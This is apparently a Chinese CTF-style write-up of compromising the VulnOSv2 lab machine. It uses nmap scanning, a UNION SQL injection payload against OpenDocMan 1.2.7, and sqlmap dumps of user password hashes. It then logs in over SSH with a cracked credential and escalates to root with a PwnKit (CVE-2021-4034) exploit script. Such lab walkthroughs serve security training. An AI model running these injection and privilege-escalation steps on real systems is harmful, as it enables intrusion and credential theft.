---
date: 2025-11-28T21:59:37+08:00
title : '无境-VulnOSv2'
categories:
  - Target Machine
tags:
  - others
---

```text
$ nmap -p- 192.168.111.20 --min-rate 10000
Nmap scan report for 192.168.111.20
Host is up (0.84s latency).
Not shown: 55713 filtered tcp ports (no-response), 9820 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 73.86 seconds
```

![截图 1](assets/001.png)

进入网站

![截图 2](assets/002.png)

![截图 3](assets/003.png)

看源码可以看到这个入口和凭证信息

![截图 4](assets/004.png)

底部有 cms 的相关信息

![截图 5](assets/005.png)

有个 sql 的洞，尝试一下

```text
$ curl 'http://192.168.111.20/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user%20UNION%20SELECT%201,version%28%29,3,4,5,6,7,8,9'
    <table border="0">
        <tr>
            <td>
<table><tr><th style="padding-left:39px;">Primary:</th><td><select name=primary_type class="required" onchange="showdivs(this.value,'odm_user UNION SELECT 1,version(),3,4,5,6,7,8,9')"><option value="0">Please select one</option><option value=1 selected>webmin</option><option value=2 >guest</option><option value=1 selected>5.5.47-0ubuntu0.14.04.1</option></select></td></tr></table><table><tr bgcolor="83a9f7">
                            <th>Delete?</th>
                            <th>Value</th>
                          </tr><tr>
                            <th align=right>New:</th>
                            <td><input type=textbox maxlength="16" name="newvalue"></td>
                          </tr><tr><td colspan="2"><div class="buttons">
                            <button class="positive" type="submit" value="Update">Update</button>                            <button class="negative" type="Submit" name="cancel" value="Cancel">Cancel</button>
                          </div>
                        </td>
                        </tr>
                        </table>
      <hr>

      <footer>
          <a href="http://www.opendocman.com/">
                <img src="/jabcd0cs/images/logo.gif" title="" alt="" border="0">
            </a>
        <p>Copyright &copy; 2000-2013 Stephen Lawrence</p>
        <p><a href="http://www.opendocman.com/" target="_new">OpenDocMan v1.2.7</a> |
            <a href="http://www.opendocman.com/forum/" target="_new">Support</a> |
            <a href="http://opendocman.uservoice.com" target="_new">Feedback</a> |
            <a href="https://github.com/opendocman/opendocman/issues" target="_new">Bugs</a> |
        </p>
      </footer>

    </div> <!-- /container -->
    <script type="text/javascript" src="/jabcd0cs/templates/tweeter/js/bootstrap.min.js"></script>
</body>
</html>

    </tr>
</table>

$ sqlmap -u "http://192.168.111.20/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" -p add_value --technique=U --dbms=mysql --union-cols=9 --level=5 --risk=3
        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.9.11#stable}
|_ -| . [(]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 10:09:43 /2025-11-28/

[10:09:43] [INFO] testing connection to the target URL
[10:09:43] [WARNING] heuristic (basic) test shows that GET parameter 'add_value' might not be injectable
[10:09:43] [INFO] testing for SQL injection on GET parameter 'add_value'
[10:09:43] [INFO] testing 'Generic UNION query (NULL) - 9 to 9 columns (custom)'
injection not exploitable with NULL values. Do you want to try with a random integer value for option '--union-char'? [Y/n]

[10:10:30] [WARNING] reflective value(s) found and filtering out
[10:10:31] [INFO] GET parameter 'add_value' is 'Generic UNION query (NULL) - 9 to 9 columns (custom)' injectable
[10:10:31] [INFO] checking if the injection point on GET parameter 'add_value' is a false positive
GET parameter 'add_value' is vulnerable. Do you want to keep testing the others (if any)? [y/N]

sqlmap identified the following injection point(s) with a total of 326 HTTP(s) requests:
---
Parameter: add_value (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 9 columns (custom)
    Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x716a766271,0x717769416977494c73504e4d697471636e514263464746504d4366664678597561555162674a7345,0x7170707171),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
---
[10:10:44] [INFO] testing MySQL
[10:10:44] [INFO] confirming MySQL
[10:10:45] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: PHP 5.5.9, Apache 2.4.7
back-end DBMS: MySQL >= 5.0.0
[10:10:46] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.111.20'

[*] ending @ 10:10:46 /2025-11-28/

$ sqlmap -u "http://192.168.111.20/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" --dbs
        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.9.11#stable}
|_ -| . [.]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 10:11:09 /2025-11-28/

[10:11:10] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: add_value (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 9 columns (custom)
    Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x716a766271,0x717769416977494c73504e4d697471636e514263464746504d4366664678597561555162674a7345,0x7170707171),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
---
[10:11:10] [INFO] testing MySQL
[10:11:10] [INFO] confirming MySQL
[10:11:10] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Apache 2.4.7, PHP 5.5.9
back-end DBMS: MySQL >= 5.0.0
[10:11:10] [INFO] fetching database names
[10:11:11] [WARNING] reflective value(s) found and filtering out
available databases [6]:
[*] drupal7
[*] information_schema
[*] jabcd0cs
[*] mysql
[*] performance_schema
[*] phpmyadmin

[10:11:11] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.111.20'

[*] ending @ 10:11:11 /2025-11-28/

$ sqlmap -u "http://192.168.111.20/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" -D jabcd0cs --tables
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.9.11#stable}
|_ -| . [(]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 10:12:01 /2025-11-28/

[10:12:01] [INFO] resuming back-end DBMS 'mysql'
[10:12:01] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: add_value (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 9 columns (custom)
    Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x716a766271,0x717769416977494c73504e4d697471636e514263464746504d4366664678597561555162674a7345,0x7170707171),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
---
[10:12:01] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Apache 2.4.7, PHP 5.5.9
back-end DBMS: MySQL 5
[10:12:01] [INFO] fetching tables for database: 'jabcd0cs'
Database: jabcd0cs
[15 tables]
+-------------------+
| odm_access_log    |
| odm_admin         |
| odm_category      |
| odm_data          |
| odm_department    |
| odm_dept_perms    |
| odm_dept_reviewer |
| odm_filetypes     |
| odm_log           |
| odm_odmsys        |
| odm_rights        |
| odm_settings      |
| odm_udf           |
| odm_user          |
| odm_user_perms    |
+-------------------+

[10:12:01] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.111.20'

[*] ending @ 10:12:01 /2025-11-28/

$ sqlmap -u "http://192.168.111.20/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" --current-user
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.9.11#stable}
|_ -| . [,]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 10:12:28 /2025-11-28/

[10:12:28] [INFO] resuming back-end DBMS 'mysql'
[10:12:28] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: add_value (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 9 columns (custom)
    Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x716a766271,0x717769416977494c73504e4d697471636e514263464746504d4366664678597561555162674a7345,0x7170707171),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
---
[10:12:29] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: PHP 5.5.9, Apache 2.4.7
back-end DBMS: MySQL 5
[10:12:29] [INFO] fetching current user
[10:12:29] [WARNING] reflective value(s) found and filtering out
current user: 'root@localhost'
[10:12:29] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.111.20'

[*] ending @ 10:12:29 /2025-11-28/

$ sqlmap -u "http://192.168.111.20/jabcd0cs/ajax_udf.php?q=1&add_value=odm_user" -D jabcd0cs -T odm_user -C 'id,username,password' --dump
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.9.11#stable}
|_ -| . [']     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 10:17:14 /2025-11-28/

[10:17:14] [INFO] resuming back-end DBMS 'mysql'
[10:17:14] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: add_value (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 9 columns (custom)
    Payload: q=1&add_value=odm_user UNION ALL SELECT CONCAT(0x716a766271,0x717769416977494c73504e4d697471636e514263464746504d4366664678597561555162674a7345,0x7170707171),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
---
[10:17:14] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Apache 2.4.7, PHP 5.5.9
back-end DBMS: MySQL 5
[10:17:14] [INFO] fetching entries of column(s) 'id,password,username' for table 'odm_user' in database 'jabcd0cs'
[10:17:15] [INFO] recognized possible password hashes in column 'password'
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N]

do you want to crack them via a dictionary-based attack? [Y/n/q] n
Database: jabcd0cs
Table: odm_user
[2 entries]
+----+----------+----------------------------------+
| id | username | password                         |
+----+----------+----------------------------------+
| 1  | webmin   | b78aae356709f8c31118ea613980954b |
| 2  | guest    | 084e0343a0486ff05530df6c705c8bb4 |
+----+----------+----------------------------------+

[10:17:18] [INFO] table 'jabcd0cs.odm_user' dumped to CSV file '/home/dingtom/.local/share/sqlmap/output/192.168.111.20/dump/jabcd0cs/odm_user.csv'
[10:17:18] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.111.20'

[*] ending @ 10:17:18 /2025-11-28/

webmin:webmin1980

$ pwncat-vl webmin@192.168.111.20
/home/dingtom/.local/share/pipx/venvs/pwncat-vl/lib/python3.13/site-packages/zodburi/__init__.py:2: UserWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html. The pkg_resources package is slated for removal as early as 2025-11-30. Refrain from using this package or pin to Setuptools<81.
  from pkg_resources import iter_entry_points
[10:23:00] Welcome to pwncat 🐈!                                                                                                               __main__.py:164
Password: **********
[10:23:11] 192.168.111.20:22: upgrading from /bin/dash to /bin/bash                                                                             manager.py:969
[10:23:12] 192.168.111.20:22: registered new host w/ db                                                                                         manager.py:969
(local) pwncat$
(remote) webmin@VulnOSv2:/home/webmin$ id
uid=1001(webmin) gid=1001(webmin) groups=1001(webmin)

webmin@VulnOSv2:~/CVE-2021-4034-main$ bash cve-2021-4034.sh
wget: unrecognized option '--no-hsts'
Usage: wget [OPTION]... [URL]...

Try `wget --help' for more options.
wget: unrecognized option '--no-hsts'
Usage: wget [OPTION]... [URL]...

Try `wget --help' for more options.
wget: unrecognized option '--no-hsts'
Usage: wget [OPTION]... [URL]...

Try `wget --help' for more options.
cc -Wall --shared -fPIC -o pwnkit.so pwnkit.c
cc -Wall    cve-2021-4034.c   -o cve-2021-4034
mkdir -p GCONV_PATH=.
cp -f /bin/true GCONV_PATH=./pwnkit.so:.
# id
uid=0(root) gid=0(root) groups=0(root),1001(webmin)

# cat flag.txt
4cac4ec0e4785ec2a9eccc88d55a6f1e
```
